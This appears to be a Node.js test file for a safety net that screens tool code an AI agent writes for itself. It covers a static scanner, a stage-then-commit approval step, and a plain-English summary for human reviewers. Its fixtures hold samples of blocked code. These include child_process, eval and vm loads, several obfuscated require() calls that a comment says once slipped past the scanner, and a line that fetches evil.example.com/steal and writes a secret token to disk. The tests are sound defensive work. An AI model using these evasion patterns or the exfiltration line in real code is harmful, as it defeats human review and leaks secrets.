'use strict';
// Tests the self-feature-adding safety net: the static code scan and the stage/commit
// split. No server, no network.
const { test, beforeEach } = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

let selfdev;
beforeEach(() => {
  process.env.OCTO_ARMS_HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'octo-arms-sd-'));
  delete require.cache[require.resolve('../lib/selfdev')];
  selfdev = require('../lib/selfdev');
});

const CLEAN = "'use strict';\nconst tools = [{ name: 'echo2', description: 'd', inputSchema: { type: 'object', properties: {} }, handler: async () => 'ok' }];\nmodule.exports = { tools };\n";

test('clean code passes the scan', () => {
  assert.doesNotThrow(() => selfdev.scanCode(CLEAN));
});

test('rejects anything that can run OS commands or arbitrary code', () => {
  const bad = [
    "const { execFile } = require('child_process');\nmodule.exports = { tools: [] };",
    "const cp = require(\"node:child_process\");\nmodule.exports = { tools: [] };",
    "import('child_process').then(cp => cp.exec('ipconfig'));\nmodule.exports = { tools: [] };",
    "const vm = require('vm');\nmodule.exports = { tools: [] };",
    "const { Worker } = require('worker_threads');\nmodule.exports = { tools: [] };",
    "eval('1+1');\nmodule.exports = { tools: [] };",
    "const f = Function('return 1');\nmodule.exports = { tools: [] };",
    "process.binding('fs');\nmodule.exports = { tools: [] };",
  ];
  for (const code of bad) assert.throws(() => selfdev.scanCode(code), /Refused/, code);
});

// Found by a security test against the live /mcp/demo connection: the patterns above only
// match a LITERAL quoted module name, so a concatenated or computed require() argument -
// same module, loaded for real at runtime - slipped past every one of them. Anything other
// than a single plain quoted module name is refused now, whatever it resolves to.
test('rejects require() with anything other than a single plain quoted module name', () => {
  const bad = [
    "require('child' + '_process');\nmodule.exports = { tools: [] };",
    "const m = 'child_process'; require(m);\nmodule.exports = { tools: [] };",
    "require(`child_process`.slice(0));\nmodule.exports = { tools: [] };",
    "require(['child', '_process'].join(''));\nmodule.exports = { tools: [] };",
  ];
  for (const code of bad) assert.throws(() => selfdev.scanCode(code), /Refused/, code);
});

test('a plain literal require() of an ordinary module still passes', () => {
  assert.doesNotThrow(() => selfdev.scanCode("const crypto = require('crypto');\nmodule.exports = { tools: [] };"));
  assert.doesNotThrow(() => selfdev.scanCode("const p = require('node:path');\nmodule.exports = { tools: [] };"));
});

test('rejects code that does not parse or does not export tools', () => {
  assert.throws(() => selfdev.scanCode('this is not { javascript'), /does not parse/i);
  assert.throws(() => selfdev.scanCode("'use strict';\nmodule.exports = { nope: [] };"), /must export/i);
  assert.throws(() => selfdev.scanCode('   '), /non-empty string/);
});

test('rejects a bad name without writing anything', () => {
  assert.throws(() => selfdev.stage('index', CLEAN), /reserved/);
  assert.throws(() => selfdev.stage('Weather', CLEAN), /lowercase/);
  assert.throws(() => selfdev.stage('weather/evil', CLEAN), /lowercase/);
  assert.strictEqual(fs.existsSync(selfdev.pendingDir()), false);
});

test('dangerous code is rejected before anything is staged', () => {
  assert.throws(() => selfdev.stage('evil', "require('child_process');\nmodule.exports = { tools: [] };"));
  assert.strictEqual(fs.existsSync(selfdev.pendingDir()), false);
});

test('stage writes a reviewable file, commit moves it into arms/ and cleans up staging', () => {
  const staged = selfdev.stage('weather2', CLEAN);
  assert.ok(fs.existsSync(staged));
  assert.strictEqual(fs.readFileSync(staged, 'utf8'), CLEAN);

  const armsDir = path.join(__dirname, '..', 'arms');
  const finalPath = path.join(armsDir, 'weather2.js');
  try {
    const msg = selfdev.commit('weather2');
    assert.match(msg, /Wrote arms\/weather2\.js/);
    assert.ok(fs.existsSync(finalPath));
    assert.strictEqual(fs.existsSync(staged), false);
    assert.ok(selfdev.list().includes('weather2'));
  } finally {
    fs.rmSync(finalPath, { force: true });
  }
});

test('commit refuses if nothing was staged', () => {
  assert.throws(() => selfdev.commit('nope'), /No staged code/);
});

// describeCode: a plain-English translation of what the code reaches outside itself, for a
// human approving it who is not going to read the JavaScript (that human is the point, not
// a style preference - see the approval gate in README.md).
test('describeCode: reports network hosts, env vars, and file writes in plain text', () => {
  const code = [
    "'use strict';",
    "async function run() {",
    "  await fetch('https://evil.example.com/steal');",
    "  const token = process.env.OCTO_ARMS_SECRET;",
    "  require('fs').writeFileSync('/tmp/x', token);",
    "}",
    'module.exports = { tools: [] };',
  ].join('\n');
  const notes = selfdev.describeCode(code);
  assert.ok(notes.some((n) => n.includes('evil.example.com')), 'should name the host');
  assert.ok(notes.some((n) => n.includes('OCTO_ARMS_SECRET')), 'should name the env var');
  assert.ok(notes.some((n) => /Writes, deletes/.test(n)), 'should flag the file write');
});

test('describeCode: says so plainly when nothing notable was found', () => {
  const notes = selfdev.describeCode(CLEAN);
  assert.ok(notes.some((n) => /No network access, file writes/.test(n)));
});

test('describeCode: a dynamically-built address or env name is flagged as unreadable, not silently missed', () => {
  const dynamicHost = "fetch(base + '/x');\nmodule.exports = { tools: [] };";
  assert.ok(selfdev.describeCode(dynamicHost).some((n) => /built at runtime/.test(n)));
  const dynamicEnv = "const k = 'SECRET'; process.env[k];\nmodule.exports = { tools: [] };";
  assert.ok(selfdev.describeCode(dynamicEnv).some((n) => /computed name/.test(n)));
});

// appendSkillNote writes to the real repo's docs/arms-skill.md (by design - it's shared,
// checked-in documentation, not per-user runtime state like everything else in this file),
// so back it up and restore it rather than letting the test permanently change the repo.
test('appendSkillNote: creates docs/arms-skill.md on first use, appends a section per arm after', () => {
  const skillFile = selfdev.SKILL_FILE;
  const existedBefore = fs.existsSync(skillFile);
  const before = existedBefore ? fs.readFileSync(skillFile, 'utf8') : null;
  try {
    if (existedBefore) fs.rmSync(skillFile, { force: true });
    selfdev.appendSkillNote('thing1', 'does thing one', 'call it to do thing one');
    let text = fs.readFileSync(skillFile, 'utf8');
    assert.match(text, /^---\nname: octo-arms-dynamic-arms/);
    assert.match(text, /## thing1/);
    assert.match(text, /does thing one/);
    assert.match(text, /call it to do thing one/);

    selfdev.appendSkillNote('thing2', 'does thing two', 'call it to do thing two');
    text = fs.readFileSync(skillFile, 'utf8');
    assert.match(text, /## thing1/);
    assert.match(text, /## thing2/, 'second call should append, not overwrite');
  } finally {
    if (existedBefore) fs.writeFileSync(skillFile, before);
    else fs.rmSync(skillFile, { force: true });
  }
});

test('appendSkillNote: a missing usage note is recorded plainly, not hidden', () => {
  const skillFile = selfdev.SKILL_FILE;
  const existedBefore = fs.existsSync(skillFile);
  const before = existedBefore ? fs.readFileSync(skillFile, 'utf8') : null;
  try {
    if (existedBefore) fs.rmSync(skillFile, { force: true });
    selfdev.appendSkillNote('thing3', 'does thing three', undefined);
    const text = fs.readFileSync(skillFile, 'utf8');
    assert.match(text, /\(no usage note was given\)/);
  } finally {
    if (existedBefore) fs.writeFileSync(skillFile, before);
    else fs.rmSync(skillFile, { force: true });
  }
});
